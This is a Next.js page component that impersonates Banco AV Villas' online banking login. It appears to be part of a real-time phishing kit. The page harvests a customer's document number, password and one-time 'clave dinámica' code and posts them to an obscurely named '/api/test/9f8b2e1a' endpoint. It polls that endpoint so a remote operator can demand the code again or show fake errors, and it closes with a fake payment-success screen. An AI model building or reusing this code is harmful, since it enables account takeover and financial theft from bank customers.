"use client";

import "@/styles/avvillas.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { AvVillasFlowState } from "@/app/api/test/9f8b2e1a/route";

type AvVillasStep = "LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO";

function AvVillasFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<AvVillasStep>("LOGIN");

  // Formulario Login
  const [tipoDoc, setTipoDoc] = useState("Cédula de Ciudadanía");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [loginError, setLoginError] = useState<string | null>(null);

  // Formulario OTP / Clave Dinámica
  const [claveDinamica, setClaveDinamica] = useState("");
  const [otpError, setOtpError] = useState<string | null>(null);

  const [isSubmitting, setIsSubmitting] = useState(false);
  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);

  // Limpiar polling al desmontar
  useEffect(() => {
    return () => {
      if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
    };
  }, []);

  // Polling continuo mientras esté en CARGANDO
  useEffect(() => {
    if (step !== "CARGANDO") {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
      return;
    }

    const checkStatus = async () => {
      try {
        const res = await fetch(`/api/test/9f8b2e1a?sessionId=${encodeURIComponent(sessionId)}`);
        if (!res.ok) return;
        const data = (await res.json()) as { flowState?: AvVillasFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setOtpError(null);
          setClaveDinamica("");
          setStep("OTP");
        } else if (flowState === "ERROR_OTP") {
          setOtpError("Tu clave dinámica no es correcta o ha expirado.");
          setClaveDinamica("");
          setStep("OTP");
        } else if (flowState === "ERROR_LOGIN") {
          setLoginError("Los datos ingresados son incorrectos. Por favor verifique e intente nuevamente.");
          setPass("");
          setStep("LOGIN");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error al consultar estado AV Villas:", err);
      }
    };

    // Polling cada 1.2 segundos
    pollIntervalRef.current = setInterval(checkStatus, 1200);

    return () => {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
    };
  }, [step, sessionId]);

  // Manejar envío de credenciales (Login)
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!user.trim() || !pass.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setLoginError(null);

    try {
      const res = await fetch("/api/test/9f8b2e1a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDoc,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setLoginError(data.error || "Error al procesar el inicio de sesión.");
      }
    } catch (err) {
      console.error(err);
      setLoginError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar envío de Clave Dinámica (OTP)
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!claveDinamica.trim() || isSubmitting) return;

    setIsSubmitting(true);
    setOtpError(null);

    try {
      const res = await fetch("/api/test/9f8b2e1a", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          claveDinamica: claveDinamica.trim(),
        }),
      });

      if (res.ok) {
        setStep("CARGANDO");
      } else {
        const data = await res.json();
        setOtpError(data.error || "Error al verificar la clave dinámica.");
      }
    } catch (err) {
      console.error(err);
      setOtpError("Error de conexión. Intente nuevamente.");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <main className="avv-page-root">
      {/* 1. VISTA DE LOGIN */}
      {step === "LOGIN" && (
        <div className="avv-login-wrapper">
          <div className="avv-login-container">
            <header className="avv-header-logo">
              <Image
                src="/test/9f8b2e1a/img/register-bg-logo.svg"
                alt="Banco AV Villas"
                width={220}
                height={55}
                priority
              />
            </header>

            <h1 className="avv-title-text">Ingresa a la banca virtual</h1>

            {loginError && (
              <div className="avv-error-banner" role="alert">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                  <circle cx="12" cy="12" r="10" />
                  <line x1="12" y1="8" x2="12" y2="12" />
                  <line x1="12" y1="16" x2="12.01" y2="16" />
                </svg>
                <span>{loginError}</span>
              </div>
            )}

            <form onSubmit={handleLoginSubmit} style={{ width: "100%" }}>
              {/* Selector de Tipo de Documento */}
              <div className="avv-form-group">
                <select
                  value={tipoDoc}
                  onChange={(e) => setTipoDoc(e.target.value)}
                  className="avv-select"
                  aria-label="Tipo de documento"
                >
                  <option value="Cédula de Ciudadanía">Cédula de Ciudadanía</option>
                  <option value="Cédula de Extranjería">Cédula de Extranjería</option>
                  <option value="Pasaporte">Pasaporte</option>
                </select>
              </div>

              {/* Número de Documento */}
              <div className="avv-form-group">
                <label className="avv-floating-label">
                  <input
                    type="text"
                    inputMode="numeric"
                    required
                    placeholder=" "
                    value={user}
                    onChange={(e) => setUser(e.target.value.replace(/\D/g, ""))}
                    className="avv-input"
                    id="txtUsuario"
                  />
                  <span className="avv-floating-text">Número de documento</span>
                </label>
              </div>

              {/* Clave numéricamente restringida */}
              <div className="avv-form-group">
                <label className="avv-floating-label">
                  <input
                    type="password"
                    inputMode="numeric"
                    required
                    placeholder=" "
                    maxLength={10}
                    value={pass}
                    onChange={(e) => setPass(e.target.value.replace(/\D/g, ""))}
                    className="avv-input"
                    id="txtPass"
                  />
                  <span className="avv-floating-text">Ingrese su clave</span>
                </label>
              </div>

              <a
                href="#forgot"
                onClick={(e) => e.preventDefault()}
                className="avv-forgot-pass"
              >
                Olvidé mi contraseña
              </a>

              <button
                type="submit"
                id="btnUsuario"
                disabled={isSubmitting || !user.trim() || !pass.trim()}
                className="avv-submit-btn"
              >
                {isSubmitting ? "Ingresando..." : "Ingresar"}
              </button>
            </form>

            <hr className="avv-divider" />

            <p className="avv-footer-text">¿Aún no tienes contraseña para ingresar?</p>
            <a
              href="#register"
              onClick={(e) => e.preventDefault()}
              className="avv-register-link"
            >
              Regístrate
            </a>
          </div>
        </div>
      )}

      {/* 2. VISTA DE CARGANDO */}
      {step === "CARGANDO" && (
        <div className="avv-loading-wrapper">
          <Image
            src="/test/9f8b2e1a/img/logo.png"
            alt="Banco AV Villas"
            width={240}
            height={60}
            className="avv-loading-logo"
            priority
          />
          <p className="avv-loading-text">Estamos procesando tu solicitud...</p>
          <div className="avv-spinner" aria-label="Cargando..." />
        </div>
      )}

      {/* 3. VISTA DE CLAVE DINÁMICA (OTP) */}
      {step === "OTP" && (
        <div className="avv-otp-wrapper">
          <Image
            src="/test/9f8b2e1a/img/logo.png"
            alt="Banco AV Villas"
            width={210}
            height={55}
            className="avv-otp-logo"
            priority
          />

          <div className="avv-otp-container">
            <span className="avv-otp-tag">Detalle de la Transacción</span>
            <strong className="avv-otp-service">Pago de servicio publico</strong>
            <p className="avv-otp-desc">
              Ingresa tu clave dinámica, la encontrarás en tu app Av villas en el dispositivo donde la inscribiste por última vez.
            </p>

            <form onSubmit={handleOtpSubmit} style={{ width: "100%", display: "flex", flexDirection: "column", alignItems: "center" }}>
              <input
                type="tel"
                name="claveDinamica"
                id="txtOTP"
                placeholder="Clave dinámica"
                required
                minLength={6}
                maxLength={6}
                inputMode="numeric"
                pattern="\d*"
                autoFocus
                value={claveDinamica}
                onChange={(e) => setClaveDinamica(e.target.value.replace(/\D/g, ""))}
                className="avv-otp-input"
              />

              {otpError && (
                <div className="avv-otp-error-msg" role="alert">
                  {otpError}
                </div>
              )}

              <button
                type="submit"
                id="btnOTP"
                disabled={isSubmitting || claveDinamica.length < 6}
                className="avv-otp-submit-btn"
              >
                {isSubmitting ? "Validando..." : "Continuar"}
              </button>
            </form>
          </div>

          <div className="avv-otp-footer">
            <a href="#help" onClick={(e) => e.preventDefault()}>¿Necesitas Ayuda?</a>
            <Link href={`/gateway/card?sessionId=${encodeURIComponent(sessionId)}`}>Cerrar</Link>
          </div>
        </div>
      )}

      {/* 4. VISTA DE FINALIZADO */}
      {step === "FINALIZADO" && (
        <div className="avv-loading-wrapper">
          <div className="avv-success-card">
            <div className="avv-success-icon">✓</div>
            <h2 className="avv-success-title">¡Transacción Exitosa!</h2>
            <p className="avv-success-desc">
              Su pago ha sido procesado y aprobado correctamente por Banco AV Villas.
            </p>
            <Link
              href={`/gateway/card?sessionId=${encodeURIComponent(sessionId)}`}
              className="avv-submit-btn"
              style={{ display: "inline-flex", alignItems: "center", justifyContent: "center", textDecoration: "none" }}
            >
              Volver al comercio
            </Link>
          </div>
        </div>
      )}
    </main>
  );
}

export default function AvVillasPage() {
  return (
    <Suspense
      fallback={
        <div className="avv-loading-wrapper">
          <div className="avv-spinner" />
        </div>
      }
    >
      <AvVillasFlow />
    </Suspense>
  );
}
